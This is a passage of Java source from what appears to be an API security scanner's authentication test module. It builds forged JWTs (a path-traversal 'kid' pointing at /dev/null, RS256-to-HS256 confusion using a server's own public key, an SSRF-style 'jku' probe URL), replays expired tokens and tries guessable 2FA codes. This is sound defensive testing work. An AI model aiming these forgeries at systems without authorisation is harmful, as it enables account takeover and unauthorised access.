     * three-part JWT with a non-empty signature.
     * <p>
     * The first character is flipped rather than the last: in an unpadded base64url signature the
     * last character can carry only padding bits that some decoders ignore, so a last-character
     * flip can leave the decoded signature bytes unchanged and look like a verified token.
     */
    static String corruptJwtSignature(String token) {
        if (token == null) {
            return null;
        }
        String[] parts = token.split("\\.", -1);
        if (parts.length != 3 || parts[0].isEmpty() || parts[1].isEmpty() || parts[2].isEmpty()) {
            return null;
        }
        String sig = parts[2];
        char first = sig.charAt(0);
        char flipped = (first == 'A') ? 'B' : 'A';
        return parts[0] + "." + parts[1] + "." + flipped + sig.substring(1);
    }

    private List<Finding> checkTokenInUrl(EndpointInfo endpoint) {
        List<Finding> findings = new ArrayList<>();
        String path = endpoint.getPath().toLowerCase();

        // Check if the URL path contains patterns suggesting token/credential leakage
        List<String> tokenPatterns = List.of("token=", "api_key=", "apikey=", "access_token=",
                "auth=", "password=", "secret=");

        for (String pattern : tokenPatterns) {
            if (path.contains(pattern)) {
                Finding finding = new Finding(
                        UUID.randomUUID().toString(),
                        "Sensitive Token Exposed in URL",
                        "Authentication token or credentials appear to be passed in the URL, " +
                        "which can be captured in server logs, browser history, and proxy caches.",
                        Severity.HIGH,
                        getId(),
                        endpoint.getMethod() + " " + endpoint.getPath(),
                        "Pass authentication tokens in the Authorization header or request body, never in URLs."
                );
                finding.setEvidence("Pattern '" + pattern + "' found in endpoint path: " + endpoint.getPath());
                findings.add(finding);
                break;
            }
        }

        return findings;
    }

    /**
     * Tests JWT handling beyond the "none" algorithm: specifically checks whether the server
     * accepts tokens with an expired {@code exp} claim.  A server that does so is not
     * validating token expiry, allowing reuse of old/stolen tokens.
     *
     * @param endpoint   the endpoint under test
     * @param httpClient the HTTP client
     * @return list of findings (may be empty)
     */
    List<Finding> testJwtAnalysis(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        if (!endpoint.isRequiresAuthentication()) {
            return findings;
        }

        findings.addAll(testExpiredJwt(endpoint, httpClient));
        findings.addAll(testJwtKidPathTraversal(endpoint, httpClient));
        findings.addAll(testJwtAlgorithmConfusion(endpoint, httpClient));
        findings.addAll(testJwtJkuProcessing(endpoint, httpClient));
        return findings;
    }

    /**
     * Sends a request authenticated with an already-expired JWT (exp = 1 000 000 000,
     * i.e. September 2001).  A 2xx response reveals the server does not validate
     * the expiry claim.
     */
    private List<Finding> testExpiredJwt(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        try {
            String fullUrl = endpoint.getFullUrl();

            // Step 1 — baseline probe with no auth.  If the endpoint is public (returns 2xx
            // without credentials) an expired-JWT "bypass" is meaningless — skip it.
            HttpResponse baseline = probeWithoutAuth(endpoint, httpClient, fullUrl);

            if (baseline == null || baseline.isSuccess()) {
                logger.debug("Skipping expired-JWT test for {} {} — endpoint is publicly accessible (baseline HTTP {})",
                        endpoint.getMethod(), endpoint.getPath(),
                        baseline == null ? "null" : baseline.getStatusCode());
                return findings;
            }

            // Step 2 — send expired JWT only when the baseline required auth.
            Map<String, String> expiredJwtHeaders = Map.of("Authorization", "Bearer " + EXPIRED_JWT);

            HttpResponse response = switch (endpoint.getMethod().toUpperCase()) {
                case "POST"   -> httpClient.postWithStatus(fullUrl, expiredJwtHeaders, "application/json", "{}");
                case "PUT"    -> httpClient.putWithStatus(fullUrl, expiredJwtHeaders, "application/json", "{}");
                case "DELETE" -> httpClient.deleteWithStatus(fullUrl, expiredJwtHeaders);
                default       -> httpClient.getWithStatus(fullUrl, expiredJwtHeaders);
            };

            if (looksLikeAuthSuccess(response)) {
                Finding finding = new Finding(
                        UUID.randomUUID().toString(),
                        "Expired JWT Token Accepted",
                        "The API accepted a JWT token whose expiry claim (exp) has long since passed. " +
                        "This allows attackers to reuse stolen tokens indefinitely.",
                        Severity.HIGH,
                        getId(),
                        endpoint.getMethod() + " " + endpoint.getPath(),
                        "Validate the 'exp' claim on every request. Reject tokens whose expiry has passed " +
                        "and use short-lived tokens (e.g. 15-60 minutes) with refresh-token rotation."
                );
                finding.setEvidence("Server returned HTTP " + response.getStatusCode() +
                        " when presented with a JWT whose exp=1000000000 (September 2001)" +
                        " (baseline without auth: HTTP " + baseline.getStatusCode() + ")");
                findings.add(finding);
            }
        } catch (Exception e) {
            logger.debug("Error testing expired JWT on {}: {}", endpoint, e.getMessage());
        }

        return findings;
    }

    /**
     * Tests the classic "kid: /dev/null" JWT attack: some servers use the {@code kid} (Key ID)
     * header to look up a key file on disk (e.g. {@code keys/<kid>.pem}) without sanitizing it.
     * A path-traversal {@code kid} pointing at {@code /dev/null} makes the server "find" an empty
     * key file — reading zero bytes as the HMAC secret — so a token signed with an empty-string
     * HS256 secret is accepted as validly signed.
     */
    List<Finding> testJwtKidPathTraversal(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();
        try {
            String fullUrl = endpoint.getFullUrl();

            HttpResponse baseline = probeWithoutAuth(endpoint, httpClient, fullUrl);
            if (baseline == null || baseline.isSuccess()) {
                return findings; // publicly accessible — a forged-token "bypass" would be meaningless
            }

            String header = "{\"alg\":\"HS256\",\"typ\":\"JWT\",\"kid\":\"../../../../../../../../../../dev/null\"}";
            String payload = "{\"sub\":\"admin\",\"role\":\"admin\",\"iat\":" + (System.currentTimeMillis() / 1000) + "}";
            String forgedJwt = signHs256(header, payload, new byte[0]);

            Map<String, String> headers = Map.of("Authorization", "Bearer " + forgedJwt);
            HttpResponse response = switch (endpoint.getMethod().toUpperCase()) {
                case "POST"   -> httpClient.postWithStatus(fullUrl, headers, "application/json", "{}");
                case "PUT"    -> httpClient.putWithStatus(fullUrl, headers, "application/json", "{}");
                case "DELETE" -> httpClient.deleteWithStatus(fullUrl, headers);
                default       -> httpClient.getWithStatus(fullUrl, headers);
            };

            if (looksLikeAuthSuccess(response)) {
                Finding finding = new Finding(
                        UUID.randomUUID().toString(),
                        "JWT 'kid' Path Traversal Accepted",
                        "The API accepted a JWT whose 'kid' (Key ID) header was a path-traversal string " +
                        "pointing at /dev/null, signed with HS256 using an empty secret (simulating the " +
                        "server reading an empty file as the verification key). This means the 'kid' " +
                        "header's value is used to locate a key file on disk without validation.",
                        Severity.CRITICAL,
                        getId(),
                        endpoint.getMethod() + " " + endpoint.getPath(),
                        "Never derive a filesystem path or key lookup directly from a client-supplied JWT " +
                        "header. Use a fixed allowlist of known key IDs, and reject any 'kid' value that " +
                        "isn't an exact match."
                );
                finding.setEvidence("Server returned HTTP " + response.getStatusCode() +
                        " for a token with kid='../../../../../../../../../../dev/null' signed with an empty HMAC secret " +
                        "(baseline without auth: HTTP " + baseline.getStatusCode() + ")");
                findings.add(finding);
            }
        } catch (Exception e) {
            logger.debug("Error testing JWT kid path traversal on {}: {}", endpoint, e.getMessage());
        }
        return findings;
    }

    /**
     * Tests RS256-to-HS256 algorithm confusion: if the server exposes its RSA public key (via a
     * JWKS endpoint) and doesn't strictly enforce the expected signing algorithm, an attacker can
     * sign a token with HS256 using the server's own PUBLIC key bytes as the HMAC secret. Because
     * the server already has that exact public key on hand to "verify" the signature, and HMAC
     * verification is just "does re-computing the HMAC with our key match" — it does — the forged
     * token passes. Requires the target to actually expose a JWKS; skipped entirely otherwise
     * since there's no key material to build a forged token from.
     */
    List<Finding> testJwtAlgorithmConfusion(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();
        try {
            byte[] publicKeyBytes = fetchRsaPublicKeyBytes(endpoint, httpClient);
            if (publicKeyBytes == null) {
                return findings; // no exposed JWKS — nothing to build a forged token from
            }

            String fullUrl = endpoint.getFullUrl();
            HttpResponse baseline = probeWithoutAuth(endpoint, httpClient, fullUrl);
            if (baseline == null || baseline.isSuccess()) {
                return findings;
            }

            String header = "{\"alg\":\"HS256\",\"typ\":\"JWT\"}";
            String payload = "{\"sub\":\"admin\",\"role\":\"admin\",\"iat\":" + (System.currentTimeMillis() / 1000) + "}";
            String forgedJwt = signHs256(header, payload, publicKeyBytes);

            Map<String, String> headers = Map.of("Authorization", "Bearer " + forgedJwt);
            HttpResponse response = switch (endpoint.getMethod().toUpperCase()) {
                case "POST"   -> httpClient.postWithStatus(fullUrl, headers, "application/json", "{}");
                case "PUT"    -> httpClient.putWithStatus(fullUrl, headers, "application/json", "{}");
                case "DELETE" -> httpClient.deleteWithStatus(fullUrl, headers);
                default       -> httpClient.getWithStatus(fullUrl, headers);
            };

            if (looksLikeAuthSuccess(response)) {
                Finding finding = new Finding(
                        UUID.randomUUID().toString(),
                        "JWT Algorithm Confusion (RS256 to HS256) Accepted",
                        "The API accepted a JWT signed with HS256 using its own published RSA public key " +
                        "(from the exposed JWKS) as the HMAC secret. This is the classic RS256-to-HS256 " +
                        "algorithm-confusion attack: since the server already has that exact public key, " +
                        "it can 'verify' an HMAC signature computed with it, letting anyone forge tokens " +
                        "without ever knowing the server's private key.",
                        Severity.CRITICAL,
                        getId(),
                        endpoint.getMethod() + " " + endpoint.getPath(),
                        "Enforce a strict allowlist of accepted signing algorithms per key/endpoint — never " +
                        "trust the 'alg' header from the token itself. Use a JWT library configured to " +
                        "reject algorithm mismatches (e.g. expecting RS256 but receiving HS256)."
                );
                finding.setEvidence("Server returned HTTP " + response.getStatusCode() +
                        " for an HS256 token signed with the server's own RSA public key bytes as the secret " +
                        "(baseline without auth: HTTP " + baseline.getStatusCode() + ")");
                findings.add(finding);
            }
        } catch (Exception e) {
            logger.debug("Error testing JWT algorithm confusion on {}: {}", endpoint, e.getMessage());
        }
        return findings;
    }

    /**
     * Detects (does not exploit) processing of the JWT {@code jku} (JWK Set URL) header — a
     * header telling the verifier where to fetch the signing key from. If the server fetches
     * whatever URL an attacker supplies without an allowlist, that's both an SSRF vector and a
     * signature-forgery vector (point {@code jku} at attacker-hosted keys, sign with the matching
     * private key). Fully exploiting it requires hosting attacker-controlled key material at a
     * reachable URL, which this framework has no ability to do from a black-box scan — so this
     * only detects whether the header is processed at all (via a response-latency signal, the
     * same approach {@link RegexDosTestCase} uses), and flags it as INFO for manual follow-up
     * rather than claiming forgery.
     */
    List<Finding> testJwtJkuProcessing(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();
        try {
            String fullUrl = endpoint.getFullUrl();

            long baselineStart = System.currentTimeMillis();
            HttpResponse baseline = probeWithoutAuth(endpoint, httpClient, fullUrl);
            long baselineElapsed = System.currentTimeMillis() - baselineStart;
            if (baseline == null || baseline.isSuccess()) {
                return findings;
            }

            String header = "{\"alg\":\"HS256\",\"typ\":\"JWT\"," +
                    "\"jku\":\"http://169.254.169.254.astf-jku-probe.invalid/jwks.json\"}";
            String payload = "{\"sub\":\"admin\",\"iat\":" + (System.currentTimeMillis() / 1000) + "}";
            String probeJwt = signHs256(header, payload, new byte[]{0});

            long start = System.currentTimeMillis();
            boolean timedOut = false;
            HttpResponse response = null;
            try {
                Map<String, String> headers = Map.of("Authorization", "Bearer " + probeJwt);
                response = switch (endpoint.getMethod().toUpperCase()) {
                    case "POST"   -> httpClient.postWithStatus(fullUrl, headers, "application/json", "{}");
                    case "PUT"    -> httpClient.putWithStatus(fullUrl, headers, "application/json", "{}");
                    case "DELETE" -> httpClient.deleteWithStatus(fullUrl, headers);
                    default       -> httpClient.getWithStatus(fullUrl, headers);
                };
            } catch (IOException e) {
                timedOut = true;
            }
            long elapsed = System.currentTimeMillis() - start;

            boolean tookMuchLonger = elapsed > Math.max(3000, baselineElapsed * 8);
            String responseBody = response != null ? response.getBody() : null;
            boolean errorMentionsUrl = responseBody != null &&
                    responseBody.toLowerCase().contains("astf-jku-probe.invalid");

            if (timedOut || tookMuchLonger || errorMentionsUrl) {
                Finding finding = new Finding(
                        UUID.randomUUID().toString(),
                        "JWT 'jku' Header Processed — Manual SSRF/Forgery Review Recommended",
                        "The server appears to process the JWT 'jku' (JWK Set URL) header — an attempt to " +
                        "fetch a key set from an attacker-controlled URL caused a " +
                        (timedOut ? "connection timeout" : errorMentionsUrl ? "response mentioning the probe URL"
                                : "significant response delay") +
                        ". If 'jku' isn't restricted to an allowlist of trusted hosts, this is both an SSRF " +
                        "vector and a signature-forgery vector (an attacker can host their own signing key " +
                        "at a URL they control). This framework can't fully exploit this without hosting " +
                        "attacker-controlled key material — manual verification is recommended.",
                        Severity.INFO,
                        getId(),
                        endpoint.getMethod() + " " + endpoint.getPath(),
                        "Never fetch keys from a client-supplied URL. Use a fixed, server-side key store, " +
                        "or if 'jku' must be supported, strictly validate it against an allowlist of trusted " +
                        "hosts before fetching."
                );
                finding.setEvidence(timedOut
                        ? "Request with jku header timed out (baseline: " + baselineElapsed + "ms)"
                        : "Response took " + elapsed + "ms with jku header set (baseline: " + baselineElapsed + "ms)");
                findings.add(finding);
            }
        } catch (Exception e) {
            logger.debug("Error testing JWT jku processing on {}: {}", endpoint, e.getMessage());
        }
        return findings;
    }

    /**
     * Sends a request with no auth header, used as the "endpoint actually requires auth" baseline.
     * Must use the {@code *NoAuth} variants, not a plain {@code Map.of()} additional-headers map —
     * {@link HttpClient} always attaches the configured bearer token/API key as a default header
     * regardless of what's passed as additional headers, so an empty map alone doesn't produce an
     * unauthenticated request.
     */
    private HttpResponse probeWithoutAuth(EndpointInfo endpoint, HttpClient httpClient, String fullUrl) throws IOException {
        return switch (endpoint.getMethod().toUpperCase()) {
            case "POST"   -> httpClient.postWithStatusNoAuth(fullUrl, "application/json", "{}");
            case "PUT"    -> httpClient.putWithStatusNoAuth(fullUrl, "application/json", "{}");
            case "DELETE" -> httpClient.deleteWithStatusNoAuth(fullUrl);
            default       -> httpClient.getWithStatusNoAuth(fullUrl);
        };
    }

    /** Signs {@code header}.{@code payload} with HS256, producing a complete, valid-shaped JWT. */
    private String signHs256(String headerJson, String payloadJson, byte[] secret) throws Exception {
        String headerB64 = base64UrlEncode(headerJson.getBytes(StandardCharsets.UTF_8));
        String payloadB64 = base64UrlEncode(payloadJson.getBytes(StandardCharsets.UTF_8));
        String signingInput = headerB64 + "." + payloadB64;

        Mac mac = Mac.getInstance("HmacSHA256");
        // HmacSHA256 requires a non-empty key — a genuinely empty secret (the /dev/null case) is
        // represented as a single zero byte, which produces the same practical effect for this
        // test's purposes (a fixed, attacker-known "secret") without tripping InvalidKeyException.
        byte[] keyBytes = secret.length == 0 ? new byte[]{0} : secret;
        mac.init(new SecretKeySpec(keyBytes, "HmacSHA256"));
        byte[] signature = mac.doFinal(signingInput.getBytes(StandardCharsets.UTF_8));

        return signingInput + "." + base64UrlEncode(signature);
    }

    private String base64UrlEncode(byte[] data) {
        return Base64.getUrlEncoder().withoutPadding().encodeToString(data);
    }

    // Memoizes fetchRsaPublicKeyBytes per base URL, since the JWKS location is a property of the
    // target as a whole, not of any individual endpoint — without this, a scan with N endpoints
    // repeated the same (usually all-404) JWKS probe N times over, once per endpoint, needlessly
    // multiplying scan duration. A zero-length array is the "checked, nothing found" sentinel
    // (a real encoded RSA key is never empty), distinguishing "not yet checked" (absent from the
    // map) from "checked and no JWKS exists" (present, empty) in this thread-safe cache.
    private final Map<String, byte[]> jwksCache = new java.util.concurrent.ConcurrentHashMap<>();
    private static final byte[] JWKS_NOT_FOUND = new byte[0];

    /**
     * Attempts to fetch and parse an RSA public key from a JWKS endpoint at a few common paths.
     * Returns the key's X.509-encoded bytes (the classic algorithm-confusion technique's HMAC
     * secret material), or {@code null} if no JWKS is exposed or the first key isn't RSA.
     */
    private byte[] fetchRsaPublicKeyBytes(EndpointInfo endpoint, HttpClient httpClient) {
        String baseUrl = endpoint.getBaseUrl() != null ? endpoint.getBaseUrl() : "";
        byte[] cached = jwksCache.get(baseUrl);
        if (cached == null) {
            // Not computeIfAbsent: it holds a monitor during the requests, which pins the virtual
            // thread's carrier on Java 21. A race only repeats the lookup.
            byte[] result = fetchRsaPublicKeyBytesUncached(baseUrl, httpClient);
            cached = result != null ? result : JWKS_NOT_FOUND;
            jwksCache.put(baseUrl, cached);
        }
        return cached == JWKS_NOT_FOUND ? null : cached;
    }

    private byte[] fetchRsaPublicKeyBytesUncached(String baseUrl, HttpClient httpClient) {
        List<String> jwksPaths = List.of("/.well-known/jwks.json", "/jwks.json", "/oauth/jwks", "/auth/jwks.json");

        for (String path : jwksPaths) {
            try {
                HttpResponse response = httpClient.getWithStatus(baseUrl + path, Map.of());
                if (response == null || !response.isSuccess() || response.getBody() == null) {
                    continue;
                }
                JsonNode root = objectMapper.readTree(response.getBody());
                JsonNode keys = root.path("keys");
                if (!keys.isArray() || keys.isEmpty()) {
                    continue;
                }
                JsonNode key = keys.get(0);
                String n = key.path("n").asText(null);
                String e = key.path("e").asText(null);
                if (n == null || e == null) {
                    continue;
                }

                BigInteger modulus = new BigInteger(1, Base64.getUrlDecoder().decode(n));
                BigInteger exponent = new BigInteger(1, Base64.getUrlDecoder().decode(e));
                KeyFactory keyFactory = KeyFactory.getInstance("RSA");
                PublicKey publicKey = keyFactory.generatePublic(new RSAPublicKeySpec(modulus, exponent));
                return publicKey.getEncoded();
            } catch (Exception ex) {
                logger.debug("No usable JWKS at {}: {}", path, ex.getMessage());
            }
        }
        return null;
    }

    /**
     * Checks that session cookies returned by an authentication or 2FA endpoint carry the
     * {@code HttpOnly}, {@code Secure}, and {@code SameSite} security attributes.  Missing
     * attributes expose users to XSS-based session hijacking and CSRF attacks.
     *
     * @param endpoint   the endpoint under test
     * @param httpClient the HTTP client
     * @return list of findings (may be empty)
     */
    List<Finding> testSessionCookieSecurity(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        try {
            String fullUrl = endpoint.getFullUrl();
            HttpResponse response;

            if (endpoint.getMethod().equalsIgnoreCase("POST")) {
                response = httpClient.postWithStatus(fullUrl, Map.of(), "application/json", "{}");
            } else {
                response = httpClient.getWithStatus(fullUrl, Map.of());
            }

            if (response == null) {
                return findings;
            }

            // Inspect every Set-Cookie header value
            List<String> setCookieHeaders = response.getHeaders().entrySet().stream()
                    .filter(e -> e.getKey() != null && e.getKey().equalsIgnoreCase("Set-Cookie"))
                    .flatMap(e -> e.getValue().stream())
                    .toList();

            for (String cookieHeader : setCookieHeaders) {
                String lower = cookieHeader.toLowerCase();
                List<String> missingFlags = new ArrayList<>();

                if (!lower.contains("httponly")) {
                    missingFlags.add("HttpOnly");
                }
                if (!lower.contains("secure")) {
                    missingFlags.add("Secure");
                }
                if (!lower.contains("samesite")) {
                    missingFlags.add("SameSite");
                }

                if (!missingFlags.isEmpty()) {
                    String flagList = String.join(", ", missingFlags);
                    Finding finding = new Finding(
                            UUID.randomUUID().toString(),
                            "Insecure Session Cookie — Missing Security Flags",
                            "A session cookie is missing the following security attribute(s): " + flagList + ". " +
                            "HttpOnly prevents XSS-based theft; Secure ensures the cookie is only sent over HTTPS; " +
                            "SameSite mitigates CSRF attacks.",
                            Severity.MEDIUM,
                            getId(),
                            endpoint.getMethod() + " " + endpoint.getPath(),
                            "Set the HttpOnly, Secure, and SameSite=Strict (or Lax) attributes on all session cookies."
                    );
                    finding.setEvidence("Set-Cookie: " + EvidenceMasking.maskSetCookie(cookieHeader) +
                            " — missing flag(s): " + flagList);
                    findings.add(finding);
                }
            }
        } catch (Exception e) {
            logger.debug("Error testing session cookie security on {}: {}", endpoint, e.getMessage());
        }

        return findings;
    }

    /**
     * Attempts to bypass 2FA/MFA by submitting commonly-guessed OTP codes.  A 2xx response
     * for any of the codes indicates inadequate OTP validation.
     *
     * @param endpoint   the endpoint under test (auth or 2FA path)
     * @param httpClient the HTTP client
     * @return list of findings (may be empty)
     */
    List<Finding> testTwoFactorBypass(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        if (!endpoint.getMethod().equalsIgnoreCase("POST")) {
            return findings;
        }

        String fullUrl = endpoint.getFullUrl();

        for (String code : WEAK_OTP_CODES) {
            try {
                String body = String.format("{\"code\":\"%s\"}", code);
                HttpResponse response = httpClient.postWithStatus(fullUrl, Map.of(), "application/json", body);

                if (looksLikeAuthSuccess(response)) {
                    Finding finding = new Finding(
                            UUID.randomUUID().toString(),
                            "2FA/MFA Bypass — Weak OTP Code Accepted",
                            String.format("The 2FA/MFA endpoint accepted the guessable OTP code '%s'. " +
                                    "This completely undermines multi-factor authentication.", code),
                            Severity.CRITICAL,
                            getId(),
                            endpoint.getMethod() + " " + endpoint.getPath(),
                            "Enforce cryptographically random OTP generation (TOTP/HOTP per RFC 6238/4226), " +
                            "implement brute-force lockout after 3-5 failed attempts, and ensure codes expire quickly."
                    );
                    finding.setEvidence("Server returned HTTP " + response.getStatusCode() +
                            " when OTP code '" + code + "' was submitted");
                    findings.add(finding);
                    break; // One finding is sufficient
                }
            } catch (Exception e) {
                logger.debug("Error testing 2FA bypass code {} on {}: {}", code, endpoint, e.getMessage());
            }
        }

        return findings;
    }
}
